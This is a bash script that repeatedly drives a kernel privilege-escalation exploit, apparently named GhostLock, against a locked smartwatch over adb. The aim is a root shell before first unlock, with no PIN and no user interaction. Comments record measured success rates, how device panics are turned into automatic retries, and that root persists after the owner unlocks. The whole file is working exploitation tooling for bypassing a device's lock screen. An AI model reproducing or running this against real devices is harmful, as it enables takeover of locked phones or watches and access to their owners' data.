#!/usr/bin/env bash
# bfu_hunt.sh [rounds]  -- drive the chain to ROOT at BFU (lock screen), no PIN.
#
# Why this is the reliable path
# -----------------------------
# Per-prepare success measured 2026-09-30 with gl_dace103:
#   BFU  8/9 prepares landed       AFU  0/2 (Round 64: 3/3 crashes)
# A full chain needs TWO prepares (W1 = page A, W2a+W2b = page B), and a failed
# prepare does not "miss" -- it derails the walk into a stale page and the watch
# panics, i.e. it reboots itself.  At BFU that is free: the watch comes back to
# the lock screen and no human is needed.  At AFU every crash costs a PIN entry.
#
# So the stability question for the BFU path is not "make one attempt certain",
# it is "make the loop cheap", and this script is that loop:
#   wait for a booted device -> inject -> verify with /data/local/tmp/su -> repeat
# A crash is picked up by wait-for-device; a benign miss just runs again.  The
# binary is re-pushed once at the start (it survives reboots, /data persists).
#
# Result: root at BFU with no user interaction.  The user unlocks afterwards and
# the root shell keeps working (unlocking CE storage does not touch it).
#
# Env:  GL_BIN=./gl103   binary already sitting in /data/local/tmp
#       MAXROUNDS=8
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
. "$HERE/dev.sh"
BIN="${GL_BIN:-./gl103}"
MAXROUNDS="${1:-${MAXROUNDS:-8}}"
ds() { adb -s "$S" shell "$@" 2>/dev/null; }
LOG="$HERE/hunt.log"
HUNT=""   # set by check_root(); must exist for `set -u`
: >"$LOG"

# dwait() (dev.sh) is the only boot waiter that is safe right after `adb reboot`
# -- it requires the boot id to CHANGE, because `adb reboot` returns before the
# device goes down and sys.boot_completed can still read the previous boot's 1.
# It needs a snapshot to compare against, and this script also runs with the
# device already up, so take the snapshot here and only use dwait from round 2.
DACE_PREV_BOOTID="$(dbootid)"
FIRST_ROUND=1

check_root() {
  local out
  out="$(timeout 25 adb -s "$S" shell \
        "/data/local/tmp/su -c 'echo HUNT:\$(id -u):\$(getenforce)' 2>/dev/null" \
        | tr -d '\r' | grep -ao 'HUNT:[0-9]*:[A-Za-z]*' | tail -1)"
  HUNT="$out"
  case "$out" in
    HUNT:0:*) return 0 ;;
    *)        return 1 ;;
  esac
}

for r in $(seq 1 "$MAXROUNDS"); do
  echo "=== round $r/$MAXROUNDS  $(date +%H:%M:%S) $(dstate)"
  if [ "$FIRST_ROUND" = 1 ]; then
    FIRST_ROUND=0
    if [ "$(ds getprop sys.boot_completed | tr -d '\r')" != "1" ]; then
      echo "=== device not booted yet; waiting"
      dwait || { echo "=== no boot; retrying"; sleep 10; continue; }
    fi
  else
    dwait || { echo "=== device did not come back in time; retrying"; sleep 10; continue; }
  fi
  st="$(dstate)"
  case "$st" in
    *UNLOCKED*)
      echo "=== device is AFU -- this loop is for BFU; unlock costs a PIN, so"
      echo "=== run afu_shot.sh instead.  Stopping."
      exit 3 ;;
  esac
  echo "=== bfu ok; cleaning leftovers"
  dclean >/dev/null 2>&1
  # adb shell starts in /, so the binary has to be looked for in its directory.
  # And the copy must be hash-checked: a corrupted push runs but prints nothing,
  # which is indistinguishable from "no root" (see dpush in dev.sh).
  if [ -n "${GL_PUSH:-}" ]; then
    dpush "$GL_PUSH" "/data/local/tmp/${BIN#./}" || exit 4
  fi
  ds "cd /data/local/tmp && (ls $BIN >/dev/null 2>&1 || echo MISSING_BIN)" \
    | grep -q MISSING_BIN && {
      echo "=== $BIN missing in /data/local/tmp"; exit 4; }

  echo "=== injecting"
  # The background job has to be detached from the adb session, or it is killed
  # the moment the shell exits -- measured: a plain `... &` produced an EMPTY
  # log and no process at all.  The working shape is a subshell + stdin from
  # /dev/null + a short sleep so the job is started and reparented before adb
  # returns (this is the same form that produced glrun.log by hand).
  ds "cd /data/local/tmp && (GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 \
      GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FLUSH=1 GHOSTLOCK_CHILD_EXIT_SECS=45 \
      ${GL_ENV:-} nohup $BIN >>/data/local/tmp/huntrun.log 2>&1 </dev/null &) \
      ; sleep 4; pgrep -f $BIN >/dev/null 2>&1 && echo INJECTED || echo NO_PROC" \
    | tr -d '\r' | tail -1
  # watch the run: it either reaches the payload, panics (device vanishes), or stalls
  for t in $(seq 1 12); do
    sleep 8
    if ! adb devices 2>/dev/null | grep -q "^${S}[[:space:]]*device$"; then
      echo "=== round $r: device vanished at t=$((t*8))s (panic) -- it will reboot"
      sleep 5
      break
    fi
    if check_root; then
      echo "=== round $r: ROOT after $((t*8))s  (${HUNT:-none})"
      echo "ROOT $r $HUNT" >>"$LOG"
      exit 0
    fi
  done
  echo "=== round $r: no root yet (${HUNT:-none})"
  # a live-but-missed device keeps its (possibly clobbered) init_cred and may
  # still be permissive; a clean reboot is the cheapest way to reset that.
  dreboot
done
echo "=== gave up after $MAXROUNDS rounds"
exit 1
